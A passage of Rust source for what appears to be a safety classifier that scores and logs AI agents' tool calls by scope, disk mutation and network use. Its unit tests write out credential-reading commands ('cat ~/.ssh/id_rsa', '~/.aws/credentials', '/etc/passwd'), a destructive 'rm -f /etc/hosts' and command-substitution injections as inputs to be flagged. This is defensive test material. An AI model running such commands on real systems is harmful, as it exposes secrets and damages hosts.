                .or_else(|| args.get("toolName"))
                .map(|s| s.trim())
                .unwrap_or("");
            exec_basename = if !srv.is_empty() || !t_sub.is_empty() {
                format!("{}:{}", srv, t_sub)
            } else {
                tool_name.to_string()
            };
        } else if let Some(act) = args
            .get("action")
            .filter(|s| !s.is_empty())
            .or_else(|| args.get("Action").filter(|s| !s.is_empty()))
        {
            exec_basename = act.trim().to_string();
        } else if XP_FILE_EXT_TOOLS.contains(&tool_name) {
            let p = args
                .get("Path")
                .filter(|s| !s.is_empty())
                .or_else(|| args.get("TargetFile").filter(|s| !s.is_empty()))
                .or_else(|| args.get("path").filter(|s| !s.is_empty()))
                .or_else(|| args.get("file_path").filter(|s| !s.is_empty()))
                .or_else(|| args.get("target_file").filter(|s| !s.is_empty()))
                .map(|s| s.as_str())
                .unwrap_or("");
            let ext = if p.is_empty() { String::new() } else { py_splitext_ext(p) };
            exec_basename = if !ext.is_empty() {
                format!("{}:{}", tool_name, ext)
            } else {
                tool_name.to_string()
            };
        } else {
            exec_basename = tool_name.to_string();
        }

        let mut keys: Vec<String> = if all_arg_keys.is_empty() {
            args.keys().cloned().collect()
        } else {
            all_arg_keys.to_vec()
        };
        keys.retain(|k| {
            !matches!(
                k.as_str(),
                "Content"
                    | "content"
                    | "Replacement"
                    | "Target"
                    | "toolSummary"
                    | "token_budget"
                    | "StartLine"
                    | "EndLine"
                    | "ByteOffset"
                    | "WaitMsBeforeAsync"
                    | "max_content_bytes"
                    | "limit"
            )
        });
        keys.sort();
        keys.dedup();
        keys.truncate(10);
        flag_shape = keys.join(",");
    }

    let cwd_str = args
        .get("cwd")
        .filter(|s| !s.is_empty())
        .or_else(|| args.get("Cwd").filter(|s| !s.is_empty()))
        .or_else(|| payload.get("cwd").filter(|s| !s.is_empty()))
        .map(|s| s.as_str())
        .unwrap_or("");
    let paths = extract_target_paths_rs(args, payload, cmds);
    let (scope_root_class_str, target_path) = strictest_scope_root_rs(&paths, cwd_str, tool_name);
    let scope_root_class = scope_root_class_str.to_string();

    let mut mutates_disk = cmd_mutates || XP_MUTATING_TOOLS.contains(&tool_name) || tool_name.ends_with("_apply_edits");
    let mut touches_network = cmd_network || XP_NETWORK_TOOLS.contains(&tool_name);
    let eb_low = exec_basename.to_ascii_lowercase();
    if tool_name == "call_mcp_tool"
        && matches!(
            eb_low.as_str(),
            "colab:execute_code"
                | "colab:create_runtime"
                | "colab:delete_runtime"
                | "colab:create_session"
                | "colab:delete_session"
        )
    {
        non_promotable = true;
        touches_network = true;
    } else if tool_name == "swarm" && eb_low == "kill" {
        mutates_disk = true;
        non_promotable = true;
    } else if tool_name == "manage_subagents" && matches!(eb_low.as_str(), "kill" | "kill_all") {
        mutates_disk = true;
        non_promotable = true;
    }

    let payload_text = args
        .get("Content")
        .filter(|s| !s.is_empty())
        .or_else(|| args.get("content").filter(|s| !s.is_empty()))
        .or_else(|| args.get("Replacement").filter(|s| !s.is_empty()))
        .map(|s| s.as_str())
        .or_else(|| cmds.first().map(|s| s.as_str()))
        .unwrap_or("");
    let plen = payload_text.len();
    let low_tp = target_path.trim().to_ascii_lowercase();
    let is_rev_draft = (scope_root_class == "shared_drafts" || scope_root_class == "agy_scratch")
        && (low_tp.ends_with(".md") || low_tp.ends_with(".json"));
    let payload_bucket = if plen == 0 {
        "0"
    } else if plen < 1024 {
        "small(<1KB)"
    } else if plen < 25_600 {
        "medium(<25KB)"
    } else if is_rev_draft {
        if plen < 65_536 {
            "medium(<64KB)"
        } else {
            "large(>=64KB)"
        }
    } else {
        "large(>=25KB)"
    }
    .to_string();

    let canonical_json = format!(
        "[\"{}\",\"{}\",\"{}\",\"{}\",{},{},\"{}\"]",
        json_escape_ascii(tool_name),
        json_escape_ascii(&exec_basename),
        json_escape_ascii(&flag_shape),
        json_escape_ascii(&scope_root_class),
        if mutates_disk { "true" } else { "false" },
        if touches_network { "true" } else { "false" },
        json_escape_ascii(&payload_bucket),
    );
    let pattern_hash = sha256_hex(canonical_json.as_bytes());
    let preview: String = if let Some(cmd0) = cmds.first() {
        cmd0.chars().take(160).collect()
    } else {
        target_path.chars().take(160).collect()
    };

    XpSkeleton {
        pattern_hash,
        tool_name: tool_name.to_string(),
        exec_basename,
        flag_shape,
        scope_root_class,
        mutates_disk,
        touches_network,
        payload_bucket,
        non_promotable,
        target_path,
        preview,
    }
}

fn lookup_xp_prior_rs(lakshmi_dir: &Path, pk: &str) -> (f64, f64, i64, i64, bool) {
    let default_val = (1.0f64, 2.0f64, 0i64, 0i64, false);
    let cache_path = lakshmi_dir.join("pattern_priors_cache.json");
    let Ok(raw) = fs::read_to_string(&cache_path) else {
        return default_val;
    };
    let bytes = raw.trim().as_bytes();
    if bytes.first() != Some(&b'{') {
        return default_val;
    }
    let mut i = 1usize;
    while i < bytes.len() {
        i = skip_json_ws(bytes, i);
        if i >= bytes.len() || bytes[i] == b'}' {
            break;
        }
        if bytes[i] == b',' {
            i += 1;
            continue;
        }
        if bytes[i] != b'"' {
            break;
        }
        let Some((key, after_key)) = parse_json_str_at(bytes, i) else {
            break;
        };
        i = skip_json_ws(bytes, after_key);
        if i >= bytes.len() || bytes[i] != b':' {
            break;
        }
        i = skip_json_ws(bytes, i + 1);
        let end = skip_json_value(bytes, i);
        if key == pk && end > i {
            if let Ok(val_str) = std::str::from_utf8(&bytes[i..end]) {
                let inner = val_str.trim().trim_start_matches('[').trim_end_matches(']');
                let parts: Vec<&str> = inner.split(',').map(|s| s.trim()).collect();
                if parts.len() >= 5 {
                    let alpha = parts[0].parse::<f64>().unwrap_or(1.0).max(0.01);
                    let beta = parts[1].parse::<f64>().unwrap_or(2.0).max(0.01);
                    let n_clean = parts[2].parse::<i64>().unwrap_or(0);
                    let d_sessions = parts[3].parse::<i64>().unwrap_or(0);
                    let non_prom = parts[4].eq_ignore_ascii_case("true") || parts[4] == "1";
                    return (alpha, beta, n_clean, d_sessions, non_prom);
                }
            }
            break;
        }
        i = end.max(i + 1);
    }
    default_val
}

pub(crate) fn compute_surprise_score_rs(
    alpha: f64,
    beta: f64,
    n_clean: i64,
    touches_network: bool,
    payload_bucket: &str,
) -> f64 {
    let alpha_f = alpha.max(0.01);
    let beta_f = beta.max(0.01);
    let total_ab = alpha_f + beta_f;
    let p_fault = beta_f / total_ab;
    let std_beta = ((alpha_f * beta_f) / ((total_ab * total_ab) * (total_ab + 1.0))).sqrt();
    let s_bayes = (p_fault + 0.5 * std_beta).min(1.0);
    let s_freq: f64 = if n_clean >= 100 {
        0.05
    } else if n_clean >= 5 {
        0.15
    } else if n_clean >= 1 {
        0.45
    } else {
        0.85
    };
    let s_boundary: f64 = if (touches_network && n_clean == 0)
        || payload_bucket == "large(>=25KB)"
        || payload_bucket == "large(>=64KB)"
    {
        0.75
    } else {
        0.0
    };
    let raw = s_boundary.max(0.45 * s_freq + 0.55 * s_bayes).min(1.0);
    (raw * 10000.0).round() / 10000.0
}

pub(crate) fn record_xp_shadow_rs(
    tool_name: &str,
    args: &HashMap<String, String>,
    all_arg_keys: &[String],
    payload: &HashMap<String, String>,
    cmds: &[String],
) {
    if env::var("WM_XP_SHADOW_OFF").ok().as_deref() == Some("1") {
        return;
    }
    let env_ldir = env::var("WM_LAKSHMI_DIR").ok().filter(|s| !s.trim().is_empty());
    let env_log = env::var("WM_XP_SHADOW_LOG").ok().filter(|s| !s.trim().is_empty());
    let env_pat_db = env::var("WM_XP_PATTERN_DB").ok().filter(|s| !s.trim().is_empty());
    let is_test_run = env::var("WM_TEST_MODE").ok().as_deref() == Some("1")
        || env::var("PYTEST_CURRENT_TEST").ok().map(|s| !s.trim().is_empty()).unwrap_or(false);
    if is_test_run && env_ldir.is_none() && env_log.is_none() && env_pat_db.is_none() {
        return;
    }
    let lakshmi_dir = if let Some(ref d) = env_ldir {
        PathBuf::from(expand_tilde(d.trim()))
    } else {
        let home = env::var("HOME").ok().filter(|s| !s.is_empty()).unwrap_or_else(|| "/tmp".to_string());
        PathBuf::from(home).join(".local/share/lakshmi")
    };
    if env_ldir.is_none() && env_log.is_none() && !lakshmi_dir.is_dir() {
        return;
    }
    let shadow_log = if let Some(ref lp) = env_log {
        PathBuf::from(expand_tilde(lp.trim()))
    } else {
        lakshmi_dir.join("xp_shadow_observations.jsonl")
    };
    record_xp_shadow_in_rs(&lakshmi_dir, &shadow_log, tool_name, args, all_arg_keys, payload, cmds);
}

pub(crate) fn record_xp_shadow_in_rs(
    lakshmi_dir: &Path,
    shadow_log: &Path,
    tool_name: &str,
    args: &HashMap<String, String>,
    all_arg_keys: &[String],
    payload: &HashMap<String, String>,
    cmds: &[String],
) {
    let skel = canonical_skeleton_rs(tool_name, args, all_arg_keys, payload, cmds);
    let agent_id = payload
        .get("agentId")
        .map(|s| s.trim())
        .filter(|s| !s.is_empty())
        .map(|s| s.to_string())
        .or_else(|| env::var("WM_AGENT_ID").ok().filter(|s| !s.trim().is_empty()))
        .unwrap_or_else(|| "hydrogen-builder".to_string());
    let pk = format!("{}:{}", agent_id, skel.pattern_hash);
    let (alpha, beta, n_clean, d_sessions, db_non_prom) = lookup_xp_prior_rs(lakshmi_dir, &pk);

    let guard_np = is_guard_file_non_promotable_rs(tool_name, args, payload, cmds);
    let non_promotable = skel.non_promotable || db_non_prom || guard_np;
    let s_score = compute_surprise_score_rs(
        alpha,
        beta,
        n_clean,
        skel.touches_network,
        &skel.payload_bucket,
    );
    let req_clean = if skel.mutates_disk { 10 } else { 5 };
    let shadow_lane = if non_promotable
        || s_score >= 0.30
        || n_clean < req_clean
        || d_sessions < 2
        || !is_scope_promotable_rs(&skel.scope_root_class, skel.mutates_disk)
    {
        "amber"
    } else {
        "green"
    };
    let triage_status = if shadow_lane == "green" { "auto_green" } else { "pending" };

    let session_id: String = payload
        .get("conversationId")
        .filter(|s| !s.trim().is_empty())
        .or_else(|| payload.get("conversation_id").filter(|s| !s.trim().is_empty()))
        .or_else(|| payload.get("session_id").filter(|s| !s.trim().is_empty()))
        .map(|s| s.trim().to_string())
        .or_else(|| env::var("ANTIGRAVITY_CONVERSATION_ID").ok().filter(|s| !s.trim().is_empty()))
        .or_else(|| env::var("WM_SESSION_ID").ok().filter(|s| !s.trim().is_empty()))
        .unwrap_or_default()
        .trim()
        .chars()
        .take(16)
        .collect();

    let ts_secs = SystemTime::now()
        .duration_since(UNIX_EPOCH)
        .map(|d| d.as_secs_f64())
        .unwrap_or(0.0);
    let ts_rounded = (ts_secs * 1000.0).round() / 1000.0;

    let line = format!(
        "{{\"ts\":{:.3},\"agent_id\":\"{}\",\"session_id\":\"{}\",\"pattern_hash\":\"{}\",\"tool_name\":\"{}\",\"exec_basename\":\"{}\",\"flag_shape\":\"{}\",\"scope_root_class\":\"{}\",\"mutates_disk\":{},\"touches_network\":{},\"payload_bucket\":\"{}\",\"non_promotable\":{},\"alpha\":{:?},\"beta\":{:?},\"n_clean\":{},\"d_sessions\":{},\"s_score\":{:?},\"lane\":\"{}\",\"triage_status\":\"{}\",\"preview\":\"{}\"}}\n",
        ts_rounded,
        json_escape(&agent_id),
        json_escape(&session_id),
        json_escape(&skel.pattern_hash),
        json_escape(&skel.tool_name),
        json_escape(&skel.exec_basename),
        json_escape(&skel.flag_shape),
        json_escape(&skel.scope_root_class),
        if skel.mutates_disk { "true" } else { "false" },
        if skel.touches_network { "true" } else { "false" },
        json_escape(&skel.payload_bucket),
        if non_promotable { "true" } else { "false" },
        alpha,
        beta,
        n_clean,
        d_sessions,
        s_score,
        shadow_lane,
        triage_status,
        json_escape(&skel.preview),
    );

    if let Ok(mut fh) = OpenOptions::new().create(true).append(true).open(&shadow_log) {
        let _ = fh.write_all(line.as_bytes());
    } else if let Some(par) = shadow_log.parent() {
        if fs::create_dir_all(par).is_ok() {
            if let Ok(mut fh) = OpenOptions::new().create(true).append(true).open(&shadow_log) {
                let _ = fh.write_all(line.as_bytes());
            }
        }
    }
}

#[cfg(test)]
mod wedge_a_v22_tests {
    use super::*;

    #[test]
    fn test_shell_wrappers_and_benign_redirects_parity() {
        let mut args = HashMap::new();
        let mut payload = HashMap::new();
        payload.insert("cwd".to_string(), "/tmp".to_string());

        for cmd in [
            "set -euo pipefail\necho hi",
            "source /tmp/env.sh",
            ". /tmp/env.sh",
            "for f in a b; do echo $f; done",
            "while true; do break; done",
            "if true; then echo ok; fi",
            "xargs rm -f",
        ] {
            args.insert("CommandLine".to_string(), cmd.to_string());
            let sk = canonical_skeleton_rs(
                "run_command",
                &args,
                &["CommandLine".to_string()],
                &payload,
                &[cmd.to_string()],
            );
            assert!(sk.non_promotable, "expected non_promotable for: {}", cmd);
        }

        for benign in [
            "ls -la 2>&1",
            "ls -la >/dev/null 2>&1",
            "ls -la 2>/dev/null",
            "ls -la &>/dev/null",
            "rg -n \"a > b\" foo.py",
            "cat <<'EOF'\nfoo > bar\nEOF",
        ] {
            args.insert("CommandLine".to_string(), benign.to_string());
            let sk = canonical_skeleton_rs(
                "run_command",
                &args,
                &["CommandLine".to_string()],
                &payload,
                &[benign.to_string()],
            );
            assert!(!sk.mutates_disk, "expected mutates_disk=false for: {}", benign);
        }

        for mutating in ["echo hi > out.txt", "echo hi >> log.txt", "cmd 1> foo"] {
            args.insert("CommandLine".to_string(), mutating.to_string());
            let sk = canonical_skeleton_rs(
                "run_command",
                &args,
                &["CommandLine".to_string()],
                &payload,
                &[mutating.to_string()],
            );
            assert!(sk.mutates_disk, "expected mutates_disk=true for: {}", mutating);
        }
    }
}

#[cfg(test)]
mod wedge_a_v23_tests {
    use super::*;

    #[test]
    fn test_is_scope_promotable_rs_parity() {
        for sc in [
            "repo_workspace",
            "shared_workspace",
            "shared_drafts",
            "shared_board",
            "agy_scratch",
            "tmp_scratch",
        ] {
            assert!(is_scope_promotable_rs(sc, false), "read {}", sc);
            assert!(is_scope_promotable_rs(sc, true), "write {}", sc);
        }
        for ro in ["lakshmi_state", "whitemagic_state", "antigravity_artifacts", "control_plane", "mcp_tool"] {
            assert!(is_scope_promotable_rs(ro, false), "read {}", ro);
            assert!(!is_scope_promotable_rs(ro, true), "write {}", ro);
        }
        for blocked in ["system_or_external", "gemini_config", "workspace_or_other"] {
            assert!(!is_scope_promotable_rs(blocked, false), "read {}", blocked);
            assert!(!is_scope_promotable_rs(blocked, true), "write {}", blocked);
        }
    }

    #[test]
    fn test_tilde_and_multi_arg_sensitive_evasion_and_whitemagic_state() {
        for cmd in [
            "cat ~/.ssh/id_ed25519",
            "cat $HOME/.ssh/id_rsa",
            "cat /tmp/ok ~/.ssh/id_rsa",
            "head -n 5 ~/.aws/credentials",
            "gpg --list-keys ~/.gnupg/secring.gpg",
            "cat /tmp/ok /etc/passwd",
        ] {
            let mut args = HashMap::new();
            args.insert("CommandLine".to_string(), cmd.to_string());
            let mut payload = HashMap::new();
            payload.insert("cwd".to_string(), "/tmp".to_string());
            let sk = canonical_skeleton_rs(
                "run_command",
                &args,
                &["CommandLine".to_string()],
                &payload,
                &[cmd.to_string()],
            );
            assert_eq!(sk.scope_root_class, "system_or_external", "cmd={}", cmd);
            assert!(!is_scope_promotable_rs(&sk.scope_root_class, sk.mutates_disk));
        }

        assert_eq!(
            classify_scope_root_rs("~/.local/share/whitemagic/waterfall/state.json", "/tmp", "read_file"),
            "whitemagic_state"
        );
        assert_eq!(
            classify_scope_root_rs("~/SharedWorkspace/drafts/a.md", "/tmp", "write_file"),
            "shared_drafts"
        );
        assert_eq!(
            classify_scope_root_rs("~/.gemini/antigravity/foo.json", "/tmp", "read_file"),
            "gemini_config"
        );
        assert_eq!(
            classify_scope_root_rs("", "", "post_message"),
            "control_plane"
        );
    }

    #[test]
    fn test_json_has_truthy_key_rs_for_wm_read_only() {
        assert!(json_has_truthy_key_rs(r#"{"mcpServers":{"whitemagic":{"env":{"WM_READ_ONLY":"1"}}}}"#, "WM_READ_ONLY"));
        assert!(json_has_truthy_key_rs(r#"{"mcpServers":{"whitemagic":{"env":{"WM_READ_ONLY": "true"}}}}"#, "WM_READ_ONLY"));
        assert!(json_has_truthy_key_rs(r#"{"mcpServers":{"whitemagic":{"env":{"WM_READ_ONLY": true}}}}"#, "WM_READ_ONLY"));
        assert!(!json_has_truthy_key_rs(r#"{"mcpServers":{"whitemagic":{"env":{"WM_READ_ONLY":"0"}}}}"#, "WM_READ_ONLY"));
    }

    #[test]
    fn test_v24_shell_chaining_substitution_and_continuation_parity() {
        let mut args = HashMap::new();
        let cont = "wm-sim log \\\n --domain harness";
        args.insert("CommandLine".to_string(), cont.to_string());
        let mut payload = HashMap::new();
        payload.insert("cwd".to_string(), "/tmp".to_string());
        let sk_cont = canonical_skeleton_rs(
            "run_command",
            &args,
            &["CommandLine".to_string()],
            &payload,
            &[cont.to_string()],
        );
        assert_eq!(sk_cont.exec_basename, "wm-sim");
        assert!(sk_cont.flag_shape.contains("--domain"));
        assert!(!sk_cont.non_promotable);

        for bad in [
            "echo a\necho b",
            "git status && echo ok",
            "git status || true",
            "git status; id",
            "git status | cat",
            "sleep 1 &",
            "echo $(id)",
            "echo `id`",
            "echo \"$(id)\"",
            "FOO=$(id) echo hi",
            "FOO=`id` echo hi",
            "cd /tmp",
            "echo ok 2>&1 | head",
        ] {
            let mut a = HashMap::new();
            a.insert("CommandLine".to_string(), bad.to_string());
            let sk = canonical_skeleton_rs(
                "run_command",
                &a,
                &["CommandLine".to_string()],
                &payload,
                &[bad.to_string()],
            );
            assert!(sk.non_promotable, "expected non_promotable for {}", bad);
        }

        for ok in [
            "grep \"a|b\" /tmp/f.txt",
            "echo \"a && b; c\"",
            "git status 2>&1",
            "git status &>/dev/null",
            "pytest -q >/dev/null 2>&1",
            "WM_FOO=bar pytest -q",
        ] {
            let mut a = HashMap::new();
            a.insert("CommandLine".to_string(), ok.to_string());
            let sk = canonical_skeleton_rs(
                "run_command",
                &a,
                &["CommandLine".to_string()],
                &payload,
                &[ok.to_string()],
            );
            assert!(!sk.non_promotable, "expected promotable for {}", ok);
        }

        let mut a_eq = HashMap::new();
        a_eq.insert("CommandLine".to_string(), "1bad=x pytest -q".to_string());
        let sk_eq = canonical_skeleton_rs(
            "run_command",
            &a_eq,
            &["CommandLine".to_string()],
            &payload,
            &["1bad=x pytest -q".to_string()],
        );
        assert_eq!(sk_eq.exec_basename, "1bad=x");
    }

    #[test]
    fn test_v24_remote_compute_and_destructive_control_plane_parity() {
        let payload = HashMap::new();
        for verb in [
            "execute_code",
            "create_runtime",
            "delete_runtime",
            "create_session",
            "delete_session",
        ] {
            let mut a = HashMap::new();
            a.insert("ServerName".to_string(), "colab".to_string());
            a.insert("ToolName".to_string(), verb.to_string());
            let sk = canonical_skeleton_rs(
                "call_mcp_tool",
                &a,
                &["ServerName".to_string(), "ToolName".to_string()],
                &payload,
                &[],
            );
            assert_eq!(sk.exec_basename, format!("colab:{}", verb));
            assert!(sk.non_promotable, "{}", verb);
            assert!(sk.touches_network, "{}", verb);
        }

        let mut a_sw = HashMap::new();
        a_sw.insert("action".to_string(), "kill".to_string());
        let sk_sw = canonical_skeleton_rs("swarm", &a_sw, &["action".to_string()], &payload, &[]);
        assert!(sk_sw.mutates_disk);
        assert!(sk_sw.non_promotable);

        let mut a_sw_ok = HashMap::new();
        a_sw_ok.insert("action".to_string(), "status".to_string());
        let sk_sw_ok = canonical_skeleton_rs("swarm", &a_sw_ok, &["action".to_string()], &payload, &[]);
        assert!(!sk_sw_ok.mutates_disk);
        assert!(!sk_sw_ok.non_promotable);

        for act in ["kill", "kill_all"] {
            let mut a_ms = HashMap::new();
            a_ms.insert("Action".to_string(), act.to_string());
            let sk_ms = canonical_skeleton_rs(
                "manage_subagents",
                &a_ms,
                &["Action".to_string()],
                &payload,
                &[],
            );
            assert!(sk_ms.mutates_disk, "{}", act);
            assert!(sk_ms.non_promotable, "{}", act);
        }
    }

    #[test]
    fn test_v25_multi_command_and_multi_path_strictest_scope() {
        let payload = HashMap::new();

        // Multi-command mutating + strictest scope from cmds[1:]
        let cmds_mut = vec!["pytest -q /tmp/ok".to_string(), "rm -f /etc/hosts".to_string()];
        let sk_mut = canonical_skeleton_rs("run_checks", &HashMap::new(), &[], &payload, &cmds_mut);
        assert!(sk_mut.non_promotable);
        assert!(sk_mut.mutates_disk);
        assert!(!sk_mut.touches_network);
        assert_eq!(sk_mut.exec_basename, "pytest");
        assert_eq!(sk_mut.scope_root_class, "system_or_external");

        // Multi-command network from cmds[1:]
        let cmds_net = vec!["pytest -q /tmp/ok".to_string(), "curl https://example.com".to_string()];
        let sk_net = canonical_skeleton_rs("run_checks", &HashMap::new(), &[], &payload, &cmds_net);
        assert!(sk_net.non_promotable);
        assert!(!sk_net.mutates_disk);
        assert!(sk_net.touches_network);
        assert_eq!(sk_net.exec_basename, "pytest");

        // Multi-command git commit / git fetch
        let cmds_gmut = vec!["pytest -q /tmp/ok".to_string(), "git commit -m test".to_string()];
        let sk_gmut = canonical_skeleton_rs("run_checks", &HashMap::new(), &[], &payload, &cmds_gmut);
        assert!(sk_gmut.non_promotable);
        assert!(sk_gmut.mutates_disk);

        let cmds_gnet = vec!["pytest -q /tmp/ok".to_string(), "git fetch origin".to_string()];
        let sk_gnet = canonical_skeleton_rs("run_checks", &HashMap::new(), &[], &payload, &cmds_gnet);
        assert!(sk_gnet.non_promotable);
        assert!(sk_gnet.touches_network);

        // Multi-path apply_edits strictest-scope
        let mut a_ed_gem = HashMap::new();
        a_ed_gem.insert(
            "edits".to_string(),
            r#"[{"path":"/home/lucas/Desktop/front burner/repos/a/foo.py"},{"path":"~/.gemini/settings.json"}]"#.to_string(),
        );
        let sk_ed_gem = canonical_skeleton_rs("apply_edits", &a_ed_gem, &["edits".to_string()], &payload, &[]);
        assert_eq!(sk_ed_gem.scope_root_class, "gemini_config");

        let mut a_ed_sys = HashMap::new();
        a_ed_sys.insert(
            "edits".to_string(),
            r#"[{"path":"/home/lucas/Desktop/front burner/repos/a/foo.py"},{"path":"/etc/hosts"}]"#.to_string(),
        );
        let sk_ed_sys = canonical_skeleton_rs("apply_edits", &a_ed_sys, &["edits".to_string()], &payload, &[]);
        assert_eq!(sk_ed_sys.scope_root_class, "system_or_external");

        // Multi-path shell args
        let mut a_sh_sys = HashMap::new();
        a_sh_sys.insert("CommandLine".to_string(), "cat /tmp/ok /etc/passwd".to_string());
        let sk_sh_sys = canonical_skeleton_rs(
            "run_command",
            &a_sh_sys,
            &["CommandLine".to_string()],
            &payload,
            &["cat /tmp/ok /etc/passwd".to_string()],
        );
        assert_eq!(sk_sh_sys.scope_root_class, "system_or_external");

        let mut a_sh_gem = HashMap::new();
        a_sh_gem.insert("CommandLine".to_string(), "cat /tmp/ok ~/.gemini/settings.json".to_string());
        let sk_sh_gem = canonical_skeleton_rs(
            "run_command",
            &a_sh_gem,
            &["CommandLine".to_string()],
            &payload,
            &["cat /tmp/ok ~/.gemini/settings.json".to_string()],
        );
        assert_eq!(sk_sh_gem.scope_root_class, "gemini_config");
    }

    #[test]
    fn test_v26_antigravity_artifacts_and_pytest_flag_shape() {
        // antigravity_artifacts read-only vs write-blocked
        for p in [
            "~/.gemini/antigravity/mcp/server/tool.py",
            "/home/user/.gemini/antigravity/brain/conv-1/plan.md",
            "~/.gemini/antigravity/builtin/skills/demo/SKILL.md",
        ] {
            assert_eq!(classify_scope_root_rs(p, "/tmp", "read_file"), "antigravity_artifacts", "p={}", p);
        }
        assert!(is_scope_promotable_rs("antigravity_artifacts", false));
        assert!(!is_scope_promotable_rs("antigravity_artifacts", true));

        // Negative boundaries
        assert_eq!(classify_scope_root_rs("~/.gemini/antigravity/mcp_config.json", "/tmp", "read_file"), "gemini_config");
        assert_eq!(classify_scope_root_rs("~/.gemini/config/rules.md", "/tmp", "read_file"), "gemini_config");
        assert_eq!(classify_scope_root_rs("~/.gemini/settings.json", "/tmp", "read_file"), "gemini_config");
        assert_eq!(classify_scope_root_rs("~/.gemini/antigravity/brain/conv-1/scratch/tmp.py", "/tmp", "write_file"), "agy_scratch");
        assert_eq!(classify_scope_root_rs("~/.gemini/antigravity/scratch/tmp.py", "/tmp", "write_file"), "agy_scratch");

        // Precision sensitive filenames -> system_or_external (even under antigravity/brain/)
        for p in [
            "~/.gemini/antigravity/brain/conv-1/oauth_token.json",
            "~/.gemini/antigravity/brain/conv-1/credentials.json",
            "~/.gemini/antigravity/brain/conv-1/token.json",
            "~/.gemini/antigravity/brain/conv-1/.env",
            "~/.gemini/antigravity/brain/conv-1/.env.local",
            "~/.gemini/antigravity/brain/conv-1/server.key",
            "~/.gemini/antigravity/brain/conv-1/cert.pem",
        ] {
            assert_eq!(classify_scope_root_rs(p, "/tmp", "read_file"), "system_or_external", "p={}", p);
        }

        // Non-sensitive repo/artifact filenames must NOT false-positive as system_or_external
        assert_eq!(classify_scope_root_rs("/repos/whitemagic-agy-kit/bin/agy-token-audit", "/tmp", "read_file"), "repo_workspace");
        assert_eq!(classify_scope_root_rs("/repos/whitemagic-agy-kit/benchmarks/AGY_SWARM_TOKEN_TELEMETRY_REPORT.md", "/tmp", "read_file"), "repo_workspace");
        assert_eq!(classify_scope_root_rs("/repos/whitemagic-agy-kit/.env.example", "/tmp", "read_file"), "repo_workspace");
        assert_eq!(classify_scope_root_rs("~/.gemini/antigravity/brain/conv-1/token_budget.json", "/tmp", "read_file"), "antigravity_artifacts");

        // Strictest-scope multi-path: antigravity_artifacts (3) + gemini_config (1) -> gemini_config
        let (sc, _) = strictest_scope_root_rs(
            &[
                "~/.gemini/antigravity/brain/conv-1/plan.md".to_string(),
                "~/.gemini/antigravity/mcp_config.json".to_string(),
            ],
            "/tmp",
            "read_file",
        );
        assert_eq!(sc, "gemini_config");

        // pytest removed from subcmd_bins: -k value does not become subcmd
        let payload = HashMap::new();
        let mut a1 = HashMap::new();
        a1.insert("CommandLine".to_string(), "pytest -q tests/a.py -k test_one".to_string());
        let sk1 = canonical_skeleton_rs(
            "run_command",
            &a1,
            &["CommandLine".to_string()],
            &payload,
            &["pytest -q tests/a.py -k test_one".to_string()],
        );
        let mut a2 = HashMap::new();
        a2.insert("CommandLine".to_string(), "pytest -q tests/a.py -k test_two".to_string());
        let sk2 = canonical_skeleton_rs(
            "run_command",
            &a2,
            &["CommandLine".to_string()],
            &payload,
            &["pytest -q tests/a.py -k test_two".to_string()],
        );
        assert_eq!(sk1.flag_shape, "-k -q");
        assert_eq!(sk2.flag_shape, "-k -q");
        assert_eq!(sk1.pattern_hash, sk2.pattern_hash);
    }

    #[test]
    fn test_v27_scope_precision_and_read_only_classes() {
        for p in [
            "~/.gemini/config/skills/sangha-whiteboard/SKILL.md",
            "/home/lucas/.gemini/config/plugins/whitemagic-agy-kit/skills/wm-fast/SKILL.md",
            "/home/lucas/.gemini/config/plugins/whitemagic-agy-kit/rules/AGENTS.md",
            "~/.gemini/config/plugins/whitemagic-agy-kit/.claude-plugin/plugin.json",
            "~/.gemini/config/plugins/whitemagic-agy-kit/plugin.json",
        ] {
            assert_eq!(classify_scope_root_rs(p, "/tmp", "read_file"), "antigravity_artifacts", "p={}", p);
        }

        for sc in ["antigravity_artifacts", "user_docs", "local_bin"] {
            assert_eq!(scope_risk_rank_rs(sc), 3, "rank {}", sc);
            assert!(is_scope_promotable_rs(sc, false), "read {}", sc);
            assert!(!is_scope_promotable_rs(sc, true), "write {}", sc);
        }

        for (p, exp) in [
            ("/home/lucas/Desktop/docs/architecture.md", "user_docs"),
            ("~/Desktop/WhiteMagic/notes.md", "user_docs"),
            ("/home/lucas/Desktop/front burner/notes/roadmap.md", "user_docs"),
            ("/home/lucas/Desktop/front burner/repos/whitemagic-agy-kit/README.md", "repo_workspace"),
            ("~/Desktop/front burner/repos/wm/src/lib.rs", "repo_workspace"),
            ("~/.local/bin/wm-sangha-dispatch", "local_bin"),
            ("/home/lucas/.local/bin/wm-waterfall", "local_bin"),
            ("~/.gemini/config/settings.json", "gemini_config"),
            ("~/.gemini/config/rules.md", "gemini_config"),
            ("~/.gemini/config/plugins/whitemagic-agy-kit/hooks/hooks.json", "gemini_config"),
            ("~/.gemini/config/plugins/whitemagic-agy-kit/hooks/pre_tool_guard.py", "gemini_config"),
            ("~/.gemini/config/plugins/whitemagic-agy-kit/skills/demo/hooks/evil.py", "gemini_config"),
            ("~/.gemini/config/plugins/whitemagic-agy-kit/skills/demo/settings.json", "gemini_config"),
            ("~/.gemini/config/plugins/whitemagic-agy-kit/rules/mcp_config.json", "gemini_config"),
            ("~/.gemini/antigravity/mcp_config.json", "gemini_config"),
            ("~/.gemini/settings.json", "gemini_config"),
            ("~/.gemini/config/skills/demo/oauth_token.json", "system_or_external"),
            ("~/.gemini/config/plugins/wm/skills/demo/.env", "system_or_external"),
            ("~/Desktop/docs/credentials.json", "system_or_external"),
            ("~/Desktop/WhiteMagic/server.key", "system_or_external"),
            ("~/Desktop/front burner/secrets/token.json", "system_or_external"),
            ("~/.local/bin/.env.local", "system_or_external"),
            ("~/.local/bin/id_rsa", "system_or_external"),
        ] {
            assert_eq!(classify_scope_root_rs(p, "/tmp", "read_file"), exp, "p={}", p);
        }

        assert!(is_scope_promotable_rs("repo_workspace", true));

        let (sc1, _) = strictest_scope_root_rs(
            &["/repos/a/f.py".to_string(), "~/Desktop/docs/a.md".to_string()],
            "/tmp",
            "apply_edits",
        );
        assert_eq!(sc1, "user_docs");
        let (sc2, _) = strictest_scope_root_rs(
            &["~/.local/bin/wm-waterfall".to_string(), "/opt/other/x.txt".to_string()],
            "/tmp",
            "apply_edits",
        );
        assert_eq!(sc2, "workspace_or_other");
        let (sc3, _) = strictest_scope_root_rs(
            &[
                "~/Desktop/docs/a.md".to_string(),
                "~/.gemini/config/plugins/wm/hooks/hooks.json".to_string(),
            ],
            "/tmp",
            "apply_edits",
        );
